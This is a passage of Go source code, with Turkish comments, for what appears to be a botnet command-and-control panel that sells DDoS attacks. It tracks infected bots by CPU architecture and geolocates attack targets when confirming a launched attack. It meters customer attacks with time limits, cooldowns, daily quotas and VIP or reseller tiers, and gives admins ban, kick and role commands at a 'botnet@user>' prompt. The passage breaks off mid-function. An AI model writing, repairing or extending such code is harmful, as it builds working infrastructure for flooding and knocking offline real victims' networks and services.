func getBotArchCounts() (x86, x64, arm, other, total int) {
	bots.Range(func(_, value interface{}) bool {
		bot := value.(*BotInfo)
		switch bot.Arch {
		case "x86":
			x86++
		case "x64":
			x64++
		case "arm":
			arm++
		default:
			other++
		}
		total++
		return true
	})
	return
}

// renderList builds the list output by replacing [placeholder] tokens in the list template.
func renderList(tmpl string) string {
	x86, x64, arm, other, total := getBotArchCounts()
	r := strings.NewReplacer(
		"[total_bots]", fmt.Sprint(total),
		"[x86_bots]", fmt.Sprint(x86),
		"[x64_bots]", fmt.Sprint(x64),
		"[arm_bots]", fmt.Sprint(arm),
		"[other_bots]", fmt.Sprint(other),
	)
	return r.Replace(tmpl)
}

// ipGeoInfo, bir IP adresi icin ip-api.com'dan cografi bilgi getirir.
// Hata durumunda ya da ozel IP ise bos degerler doner; hicbir zaman panic yapmaz.
func ipGeoInfo(target string) (country, asn, isp, region, city string) {
	country = "Unknown"
	asn = "Unknown"
	isp = "Unknown"
	region = "Unknown"
	city = "Unknown"

	// HTTP/HTTPS URL ise hostname'i ayikla (ornek: https://example.com/path -> example.com)
	if strings.HasPrefix(target, "http://") || strings.HasPrefix(target, "https://") {
		// net/url parse ile host al
		if idx := strings.Index(target, "://"); idx != -1 {
			rest := target[idx+3:]
			// path, query, fragment'i at
			if i := strings.IndexAny(rest, "/?#"); i != -1 {
				rest = rest[:i]
			}
			// port varsa at (ornek: example.com:8080 -> example.com)
			if host, _, err := net.SplitHostPort(rest); err == nil {
				target = host
			} else {
				target = rest
			}
		}
	}

	// Hedef IP mi, hostname mi? net.ParseIP ile kontrol et.
	ip := net.ParseIP(target)
	if ip == nil {
		// Hostname ise resolv et
		addrs, err := net.LookupHost(target)
		if err != nil || len(addrs) == 0 {
			return
		}
		ip = net.ParseIP(addrs[0])
	}
	if ip == nil {
		return
	}

	// Ozel/loopback adresleri icin lookup yapmaya gerek yok
	if ip.IsLoopback() || ip.IsPrivate() || ip.IsLinkLocalUnicast() {
		country = "Private"
		asn = "Private"
		isp = "Private"
		region = "Private"
		city = "Private"
		return
	}

	type geoResp struct {
		Status     string `json:"status"`
		Country    string `json:"country"`
		RegionName string `json:"regionName"`
		City       string `json:"city"`
		Isp        string `json:"isp"`
		As         string `json:"as"`
	}

	client := &http.Client{Timeout: 3 * time.Second}
	resp, err := client.Get("http://ip-api.com/json/" + ip.String() + "?fields=status,country,regionName,city,isp,as")
	if err != nil {
		return
	}
	defer resp.Body.Close()

	var geo geoResp
	if err := json.NewDecoder(resp.Body).Decode(&geo); err != nil {
		return
	}
	if geo.Status != "success" {
		return
	}

	if geo.Country != "" {
		country = geo.Country
	}
	if geo.As != "" {
		asn = geo.As
	}
	if geo.Isp != "" {
		isp = geo.Isp
	}
	if geo.RegionName != "" {
		region = geo.RegionName
	}
	if geo.City != "" {
		city = geo.City
	}
	return
}

// renderAttackSent, attack_sent.tfx template'ini saldiri bilgileriyle render eder.
func renderAttackSent(tmpl string, method string, target string, port, attackTime int) string {
	country, asn, isp, region, city := ipGeoInfo(target)
	r := strings.NewReplacer(
		"[target]", target,
		"[port]", fmt.Sprint(port),
		"[time]", fmt.Sprint(attackTime),
		"[method]", method,
		"[target_country]", country,
		"[target_asn]", asn,
		"[target_isp]", isp,
		"[target_region]", region,
		"[target_city]", city,
	)
	return r.Replace(tmpl)
}

// renderPlan builds the plan output by replacing [placeholder] tokens in the template.
func renderPlan(tmpl string, u *User) string {
	now := time.Now()

	// Calculate expiry days remaining
	expiryDays := "N/A"
	expiryDateStr := u.ExpiryDate
	if expiryDateStr != "" {
		// time.ParseInLocation: lokal timezone'da parse et; UTC offset nedeniyle
		// gun sinirinda yanlis hesaplama olmasini onler.
		expiryTime, err := time.ParseInLocation("2006-01-02", expiryDateStr, time.Local)
		if err == nil {
			diff := expiryTime.Sub(now)
			days := int(diff.Hours() / 24)
			if days < 0 {
				days = 0
			}
			expiryDays = fmt.Sprintf("%d days", days)
		}
	} else {
		expiryDateStr = "N/A"
	}

	currentDate := now.Format("2006-01-02")

	creationTime := u.CreationTime
	if creationTime == "" {
		creationTime = "N/A"
	}

	lastAttack := u.LastAttack
	if lastAttack == "" {
		lastAttack = "Never"
	}

	spamBypass := "False"
	if u.SpamBypass {
		spamBypass = "True"
	}

	role := u.Role
	if role == "" {
		role = "premium"
	}

	vip := "False"
	if u.Vip {
		vip = "True"
	}

	star := "False"
	if u.Star {
		star = "True"
	}

	theme := u.Theme
	if theme == "" {
		theme = "default"
	}

	r := strings.NewReplacer(
		"[username]", u.Username,
		"[role]", role,
		"[vip]", vip,
		"[star]", star,
		"[expiry_days]", expiryDays,
		"[expiry_date]", expiryDateStr,
		"[current_date]", currentDate,
		"[creation_time]", creationTime,
		"[total_attacks]", fmt.Sprint(u.TotalAttacks),
		"[last_attack]", lastAttack,
		"[concurrent]", fmt.Sprint(u.Concurrent),
		"[cooldown]", fmt.Sprint(u.Cooldown),
		"[spam_bypass]", spamBypass,
		"[max_time]", fmt.Sprint(u.MaxTime),
		"[theme]", theme,
		"[daily_limit]", fmt.Sprint(u.DailyAttackLimit),
	)

	return r.Replace(tmpl)
}

// incrementUserAttack updates TotalAttacks and LastAttack for a user in memory,
// then persists the change to disk asynchronously.
// NOT: Gunluk sayac artisi checkAndIncrementDailyLimit tarafindan saldiri
// onaylanmadan once atomik olarak yapilmaktadir; burada tekrar arttirilmaz.
func incrementUserAttack(username string) {
	usersMu.Lock()
	if u, ok := userMap[username]; ok {
		u.TotalAttacks++
		u.LastAttack = time.Now().Format("2006-01-02 15:04:05")
	}
	usersMu.Unlock()

	// Disk'e async yaz — ana akisi bloklamaz, veri kaybolmaz
	scheduleSaveUsersToDisk()
}

// reloadAllConfigs reloads config.json (runtime fields), users.json, methods.json
// and all prompt/display templates from disk into memory.
// ssh_port and tcp_port in config.json are intentionally ignored — changing ports
// requires reopening listeners and cannot be done at runtime.
func reloadAllConfigs(promptTemplatePath, planTemplatePath string) (newPrompt, newPlan, newHelp, newList, newMethods, newAdmin, newBanner, newAttackSent, newBanned, newInvalidCommand, newNoPermission, newMissingParams, newCooldown, newConcurrentLimit, newGlobalLimit string, err error) {
	// --- Reload config.json (runtime fields only) ---
	cfg, loadErr := loadConfig("./json/config.json")
	if loadErr != nil {
		err = fmt.Errorf("config.json yuklenemedi: %w", loadErr)
		return
	}
	configMu.Lock()
	runtimeMaxAttack = cfg.MaxAttack
	runtimeBotPassword = cfg.BotPassword
	runtimeTitleTemplate = cfg.TitleTemplate
	runtimeTitleUpdateInterval = cfg.TitleUpdateInterval
	runtimeCaptcha = cfg.Captcha
	runtimeLogging = cfg.Logging
	runtimeTemplateAnim = cfg.TemplateAnim
	runtimeTemplateAnimSpeed = cfg.TemplateAnimSpeed
	configMu.Unlock()

	// --- Reload users.json ---
	users, loadErr := loadUsers(usersFilePath)
	if loadErr != nil {
		err = fmt.Errorf("users.json yuklenemedi: %w", loadErr)
		return
	}

	usersMu.Lock()
	// Mark existing keys for removal check
	existingKeys := make(map[string]bool)
	for k := range userMap {
		existingKeys[k] = true
	}
	for i := range users {
		u := &users[i]
		if existing, ok := userMap[u.Username]; ok {
			// Once runtime alanlarini sakla, sonra disk verisini yaz,
			// ardindan runtime alanlarini geri yukle. Bu sirayla her iki
			// tarafin verileri de eksiksiz korunur.
			savedTotalAttacks := existing.TotalAttacks
			savedLastAttack := existing.LastAttack
			*existing = *u
			existing.TotalAttacks = savedTotalAttacks
			existing.LastAttack = savedLastAttack
			// DailyAttackLimit disk'ten okunur; runtime sayaci (TotalAttacks/LastAttack)
			// korunur ama limit degeri her zaman disk'ten gelir — bilerek override edilmez.
		} else {
			userMap[u.Username] = u
		}
		delete(existingKeys, u.Username)
	}
	// Remove users no longer in the file
	for k := range existingKeys {
		delete(userMap, k)
	}
	usersMu.Unlock()

	// --- Reload methods.json ---
	// IO islemi kilit disinda yapilir; sadece atama kilitlenir.
	newMethodsMap, loadErr := loadMethods("./json/methods.json")
	if loadErr != nil {
		err = fmt.Errorf("methods.json yuklenemedi: %w", loadErr)
		return
	}
	methodsMu.Lock()
	methods = newMethodsMap
	methodsMu.Unlock()

	// --- Reload roles.json ---
	newRolesMap, loadErr := loadRoles("./json/roles.json")
	if loadErr != nil {
		// (terminal log susturuldu)
	} else {
		rolesMu.Lock()
		roleMap = newRolesMap
		rolesMu.Unlock()
	}

	// --- Reload blacklist.json ---
	newBlacklist, loadErr := loadBlacklist("./json/blacklist.json")
	if loadErr != nil {
		// (terminal log susturuldu)
	} else {
		blacklistMu.Lock()
		globalBlacklist = newBlacklist
		blacklistMu.Unlock()
	}
	if p, loadErr := loadPromptTemplate(promptTemplatePath); loadErr == nil {
		newPrompt = p
	}
	if p, loadErr := loadPromptTemplate(planTemplatePath); loadErr == nil {
		newPlan = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/help.tfx"); loadErr == nil {
		newHelp = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/list.tfx"); loadErr == nil {
		newList = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/methods.tfx"); loadErr == nil {
		newMethods = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/admin.tfx"); loadErr == nil {
		newAdmin = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/banner.tfx"); loadErr == nil {
		newBanner = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/attack_sent.tfx"); loadErr == nil {
		newAttackSent = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/banned.tfx"); loadErr == nil {
		newBanned = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/invalid_command.tfx"); loadErr == nil {
		newInvalidCommand = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/no_permission.tfx"); loadErr == nil {
		newNoPermission = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/missing_params.tfx"); loadErr == nil {
		newMissingParams = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/cooldown.tfx"); loadErr == nil {
		newCooldown = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/concurrent_limit.tfx"); loadErr == nil {
		newConcurrentLimit = p
	}
	if p, loadErr := loadPromptTemplate("./utils/assets/global_limit.tfx"); loadErr == nil {
		newGlobalLimit = p
	}

	// Global template store'u guncelle — tum aktif oturumlar bir sonraki
	// template kullanimi sirasinda guncel degerleri alir.
	globalTemplatesMu.Lock()
	if newPrompt != "" {
		globalPromptTemplate = newPrompt
	}
	if newPlan != "" {
		globalPlanTemplate = newPlan
	}
	if newHelp != "" {
		globalHelpTemplate = newHelp
	}
	if newList != "" {
		globalListTemplate = newList
	}
	if newMethods != "" {
		globalMethodsTemplate = newMethods
	}
	if newAdmin != "" {
		globalAdminTemplate = newAdmin
	}
	if newBanner != "" {
		globalBannerTemplate = newBanner
	}
	if newAttackSent != "" {
		globalAttackSentTemplate = newAttackSent
	}
	if newBanned != "" {
		globalBannedTemplate = newBanned
	}
	if newInvalidCommand != "" {
		globalInvalidCommandTemplate = newInvalidCommand
	}
	if newNoPermission != "" {
		globalNoPermissionTemplate = newNoPermission
	}
	if newMissingParams != "" {
		globalMissingParamsTemplate = newMissingParams
	}
	if newCooldown != "" {
		globalCooldownTemplate = newCooldown
	}
	if newConcurrentLimit != "" {
		globalConcurrentLimitTemplate = newConcurrentLimit
	}
	if newGlobalLimit != "" {
		globalGlobalLimitTemplate = newGlobalLimit
	}
	globalTemplatesMu.Unlock()

	return
}

// getUserLimits returns the user's max_time, concurrent and cooldown limits.
// Returns 0 for each if user not found (no limit enforced).
func getUserLimits(username string) (maxTime int, concurrent int, cooldown int) {
	usersMu.RLock()
	defer usersMu.RUnlock()
	if u, ok := userMap[username]; ok {
		return u.MaxTime, u.Concurrent, u.Cooldown
	}
	return 0, 0, 0
}

// checkCooldown, kullanicinin cooldown suresini kontrol eder.
// Eger kullanici son saldirisinden bu yana cooldown suresi gecmediyse
// kalan sureyi (saniye) ve false doner. Gecmisse true doner.
//
// ONEMLI: LastAttack, incrementUserAttack tarafindan time.Now().Format(...)
// ile kaydedilir — bu deger lokal saattir. time.Parse ise timezone bilgisi
// olmayan bir string'i UTC olarak yorumlar. Sunucu UTC disinda bir
// timezone'daysa (ornegin UTC+3) parse edilen zaman gercekten 3 saat
// geride kalir ve elapsed negatif/cok kucuk cikar, remaining yanlis hesaplanir.
// Cozum: time.ParseInLocation ile string'i her zaman lokal timezone'da parse et.
func checkCooldown(username string, cooldownSec int) (bool, int) {
	if cooldownSec <= 0 {
		return true, 0
	}
	usersMu.RLock()
	u, ok := userMap[username]
	if !ok || u.LastAttack == "" {
		usersMu.RUnlock()
		return true, 0
	}
	lastAttack := u.LastAttack
	usersMu.RUnlock()

	// time.ParseInLocation: string'i lokal timezone'da yorumla.
	// time.Parse ile ayni format, ancak UTC yerine time.Local kullanilir.
	lastTime, err := time.ParseInLocation("2006-01-02 15:04:05", lastAttack, time.Local)
	if err != nil {
		return true, 0
	}
	elapsed := time.Since(lastTime)
	remaining := time.Duration(cooldownSec)*time.Second - elapsed
	if remaining <= 0 {
		return true, 0
	}
	return false, int(remaining.Seconds()) + 1
}

// dailyEntry, bir kullanicinin belirli bir gun icindeki saldiri sayisini tutar.
type dailyEntry struct {
	Date  string // "2006-01-02" formatinda
	Count int
}

// dailyCounters, kullanici bazli gunluk saldiri sayaclari icin in-memory store.
var dailyCountersMu sync.Mutex
var dailyCounters = make(map[string]dailyEntry)

// changePassCounters, kullanici bazli gunluk sifre degistirme sayaclari icin in-memory store.
// Gunluk maksimum 2 kez sifre degistirilebilir.
var changePassCountersMu sync.Mutex
var changePassCounters = make(map[string]dailyEntry)

// checkDailyAttackLimit, kullanicinin gun icindeki saldiri limitini kontrol eder.
// DailyAttackLimit <= 0 ise kontrol yapilmaz (sinirsiz).
// Eger limit doluysa (false, kullanilan, limit) doner; aksi halde (true, kullanilan, limit).
// Bu fonksiyon YALNIZCA kontrol yapar; sayaci artirmaz.
func checkDailyAttackLimit(username string) (bool, int, int) {
	usersMu.RLock()
	u, ok := userMap[username]
	if !ok {
		usersMu.RUnlock()
		return true, 0, 0
	}
	limit := u.DailyAttackLimit
	usersMu.RUnlock()

	if limit <= 0 {
		return true, 0, 0
	}

	dailyCountersMu.Lock()
	entry := dailyCounters[username]
	today := time.Now().Format("2006-01-02")
	if entry.Date != today {
		entry = dailyEntry{Date: today, Count: 0}
		dailyCounters[username] = entry
	}
	used := entry.Count
	dailyCountersMu.Unlock()

	if used >= limit {
		return false, used, limit
	}
	return true, used, limit
}

// checkAndIncrementDailyLimit, limit kontrolu ile sayac artisini tek kilit blogu
// icinde atomik olarak gerceklestirir. Race condition onlenir: iki es zamanli
// istek ayni anda "limit dolmamis" gorup ikisi birden sayaci artiramazlar.
// Limit doluysa (false, kullanilan, limit) doner ve sayaci ARTIRMAZ.
// Limit dolmamissa sayaci 1 arttirir ve (true, yeni_deger, limit) doner.
func checkAndIncrementDailyLimit(username string) (bool, int, int) {
	usersMu.RLock()
	u, ok := userMap[username]
	if !ok {
		usersMu.RUnlock()
		return true, 0, 0
	}
	limit := u.DailyAttackLimit
	usersMu.RUnlock()

	if limit <= 0 {
		return true, 0, 0
	}

	today := time.Now().Format("2006-01-02")

	dailyCountersMu.Lock()
	defer dailyCountersMu.Unlock()

	entry := dailyCounters[username]
	if entry.Date != today {
		entry = dailyEntry{Date: today, Count: 0}
	}

	if entry.Count >= limit {
		return false, entry.Count, limit
	}

	entry.Count++
	dailyCounters[username] = entry
	return true, entry.Count, limit
}

// incrementDailyCounter, kullanicinin gunluk saldiri sayacini 1 arttirir.
// Yeni gun basinda otomatik sifirlanir.
// NOT: Saldiri akisinda checkAndIncrementDailyLimit kullanilir; bu fonksiyon
// yalnizca checkAndIncrementDailyLimit'in cagrilmadigi durumlar icin kalir.
func incrementDailyCounter(username string) {
	dailyCountersMu.Lock()
	defer dailyCountersMu.Unlock()
	today := time.Now().Format("2006-01-02")
	entry := dailyCounters[username]
	if entry.Date != today {
		entry = dailyEntry{Date: today, Count: 0}
	}
	entry.Count++
	dailyCounters[username] = entry
}

// decrementDailyCounter, checkAndIncrementDailyLimit ile arttirilmis sayaci geri alir.
// Saldiri gonderimi oncesindeki bir kontrol basarisiz olursa (concurrent limiti, global
// max attack limiti vb.) sayacin yanlis azalmamasi icin bu fonksiyon cagrilir.
// Yalnizca gunun sayacini etkiler; baska bir gun icin hicbir sey yapmaz.
func decrementDailyCounter(username string) {
	dailyCountersMu.Lock()
	defer dailyCountersMu.Unlock()
	today := time.Now().Format("2006-01-02")
	entry := dailyCounters[username]
	if entry.Date != today {
		// Farkli gun — bu gun icin hic arttirilmamisti, yapacak bir sey yok.
		return
	}
	if entry.Count > 0 {
		entry.Count--
		dailyCounters[username] = entry
	}
}

// checkAndIncrementChangePassLimit, gunluk sifre degistirme limitini (2/gun) atomik olarak
// kontrol eder ve arttirir. Limit doluysa (false, kullanilan) doner; aksi halde sayaci
// 1 arttirir ve (true, yeni_deger) doner.
const changePassDailyLimit = 2

func checkAndIncrementChangePassLimit(username string) (bool, int) {
	today := time.Now().Format("2006-01-02")
	changePassCountersMu.Lock()
	defer changePassCountersMu.Unlock()
	entry := changePassCounters[username]
	if entry.Date != today {
		entry = dailyEntry{Date: today, Count: 0}
	}
	if entry.Count >= changePassDailyLimit {
		return false, entry.Count
	}
	entry.Count++
	changePassCounters[username] = entry
	return true, entry.Count
}

// isOwnerOrAdmin artik rol seviyesi kontrolu yapar: permission_lvl >= 900 olan roller
// tam yetkili sayilir. Geriye donuk uyumluluk icin korunur.
func isOwnerOrAdmin(username string) bool {
	r := getRoleOf(username)
	if r == nil {
		return false
	}
	return r.PermissionLvl >= 900
}

// isReseller artik roles.json'a gore belirlenir: admin_panel_access=true ama
// permission_lvl < 900 olan roller reseller sayilir.
func isReseller(username string) bool {
	r := getRoleOf(username)
	if r == nil {
		return false
	}
	return r.AdminPanelAccess && r.PermissionLvl < 900
}

// canUseAdminPanel kullanicinin admin paneline erisip erisemeyecegini doner.
func canUseAdminPanel(username string) bool {
	return hasAdminPanelAccess(username)
}

// registerSession aktif oturumu kick icin kaydeder, unregister fonksiyonunu doner.
// Index yerine benzersiz ID kullanilir; diger oturumlar kapandiginda index kayması
// olmaz ve her zaman dogru oturum silinir.
func registerSession(username string, cancelFn func()) func() {
	sessionsMu.Lock()
	sessionIDCounter++
	myID := sessionIDCounter
	activeSessions[username] = append(activeSessions[username], sessionEntry{id: myID, cancelFn: cancelFn})
	sessionsMu.Unlock()

	return func() {
		sessionsMu.Lock()
		list := activeSessions[username]
		for i, e := range list {
			if e.id == myID {
				activeSessions[username] = append(list[:i], list[i+1:]...)
				break
			}
		}
		sessionsMu.Unlock()
	}
}

// kickUser kullanicinin tum aktif oturumlarini kapatir. Kapatilan oturum sayisini doner.
func kickUser(target string) int {
	sessionsMu.Lock()
	list := activeSessions[target]
	delete(activeSessions, target)
	sessionsMu.Unlock()

	for _, e := range list {
		e.cancelFn()
	}
	return len(list)
}

// adminPrompt terminal prompt'unu gecici olarak degistirerek kullanicidan
// bir satir okur. ReadLine() her zaman mevcut SetPrompt degerini bastigindan,
// Write + ReadLine kombinasyonu yerine SetPrompt kullanilir; bu sayede
// "botnet@user> " promptu ile girdi uust uste binmez.
// restorePrompt: islem bittikten sonra geri yuklenecek ana prompt metni.
func adminPrompt(terminal *term.Terminal, prompt string, restorePrompt string) (string, error) {
	terminal.SetPrompt(prompt + " ")
	defer terminal.SetPrompt(restorePrompt)
	line, err := terminal.ReadLine()
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(line), nil
}

// handleAdminCommand admin komutunu isler. Taninan komutsa true, taninamadiysa false doner.
// Tum yetki kontrolleri artik roles.json'daki perm alanlari uzerinden yapilir.
func handleAdminCommand(line string, terminal *term.Terminal, adminUsername string, currentPrompt string) bool {

	// Yetki kontrol yardimcisi — kod tekrarini azaltir.
	perm := func(f func(*Role) bool) bool {
		return hasPerm(adminUsername, f)
	}

	switch line {

	case "reload":
		if !perm(func(r *Role) bool { return r.ReloadPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		terminal.Write([]byte("Konfigurasyonlar yeniden yukleniyor...\r\n"))
		_, _, _, _, _, _, _, _, _, _, _, _, _, _, _, reloadErr := reloadAllConfigs("./utils/assets/input.tfx", "./utils/assets/plan.tfx")
		if reloadErr != nil {
			terminal.Write([]byte(fmt.Sprintf("Reload hatasi: %s\r\n", reloadErr.Error())))
		} else {
			terminal.Write([]byte("Tum konfigurasyonlar basariyla yeniden yuklendi.\r\n"))
			// (terminal log susturuldu)
			writeLog(adminLogFile, fmt.Sprintf("RELOAD admin=%s", adminUsername))
		}
		return true

	case "ban":
		if !perm(func(r *Role) bool { return r.BanPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Banlanacak kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if target == adminUsername {
			terminal.Write([]byte("Kendinizi banlayamazsiniz.\r\n"))
			return true
		}
		if !canActOnTarget(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Ban = true
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		kicked := kickUser(target)
		msg := fmt.Sprintf("Kullanici banlandi: %s", target)
		if kicked > 0 {
			msg += fmt.Sprintf(" (%d aktif oturum kapatildi)", kicked)
		}
		terminal.Write([]byte(msg + "\r\n"))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("BAN admin=%s target=%s", adminUsername, target))
		return true

	case "unban":
		if !perm(func(r *Role) bool { return r.UnbanPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Bani kaldirilacak kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTarget(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		if !u.Ban {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanicinin bani zaten kaldirilmis: " + target + "\r\n"))
			return true
		}
		u.Ban = false
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("Kullanicinin bani kaldirildi: %s\r\n", target)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("UNBAN admin=%s target=%s", adminUsername, target))
		return true

	case "kick":
		if !perm(func(r *Role) bool { return r.KickPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kicklenecek kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if target == adminUsername {
			terminal.Write([]byte("Kendinizi kickleyemezsiniz.\r\n"))
			return true
		}
		if !canActOnTarget(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		usersMu.RLock()
		_, ok := userMap[target]
		usersMu.RUnlock()
		if !ok {
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		kicked := kickUser(target)
		if kicked == 0 {
			terminal.Write([]byte("Kullanicinin aktif oturumu yok: " + target + "\r\n"))
		} else {
			terminal.Write([]byte(fmt.Sprintf("Kullanici kicklendi: %s (%d oturum kapatildi)\r\n", target, kicked)))
			// (terminal log susturuldu)
			writeLog(adminLogFile, fmt.Sprintf("KICK admin=%s target=%s sessions=%d", adminUsername, target, kicked))
		}
		return true

	case "set_role":
		if !perm(func(r *Role) bool { return r.SetRolePerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		// Mevcut rolleri goster
		availableRoles := getAvailableRoleNames()
		newRole, err := adminPrompt(terminal, fmt.Sprintf("Yeni rol (%s):", strings.Join(availableRoles, "/")), currentPrompt)
		if err != nil || newRole == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		rolesMu.RLock()
		_, validRole := roleMap[strings.ToLower(newRole)]
		rolesMu.RUnlock()
		if !validRole {
			terminal.Write([]byte(fmt.Sprintf("Gecersiz rol. Gecerli roller: %s\r\n", strings.Join(availableRoles, ", "))))
			return true
		}
		// Atayan kisi yalnizca kendi seviyesinden dusuk rol atayabilir
		if !canSetRoleOnTarget(adminUsername, newRole) {
			terminal.Write([]byte("Bu rolu atamak icin yetki seviyeniz yetersiz.\r\n"))
			return true
		}
		// Hedef kullanicinin mevcut rolü de kontrol edilmeli
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Role = strings.ToLower(newRole)
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin rolu '%s' olarak guncellendi.\r\n", target, newRole)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_ROLE admin=%s target=%s new_role=%s", adminUsername, target, newRole))
		return true

	case "set_vip":
		if !perm(func(r *Role) bool { return r.SetVipPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "VIP erisimi (true/false):", currentPrompt)
		if err != nil {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		var newVal bool
		switch strings.ToLower(valStr) {
		case "true":
			newVal = true
		case "false":
			newVal = false
		default:
			terminal.Write([]byte("Gecersiz deger. 'true' veya 'false' girin.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Vip = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin vip degeri '%v' olarak guncellendi.\r\n", target, newVal)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_VIP admin=%s target=%s value=%v", adminUsername, target, newVal))
		return true

	case "set_star":
		if !perm(func(r *Role) bool { return r.SetStarPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Star erisimi (true/false):", currentPrompt)
		if err != nil {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		var newVal bool
		switch strings.ToLower(valStr) {
		case "true":
			newVal = true
		case "false":
			newVal = false
		default:
			terminal.Write([]byte("Gecersiz deger. 'true' veya 'false' girin.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Star = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
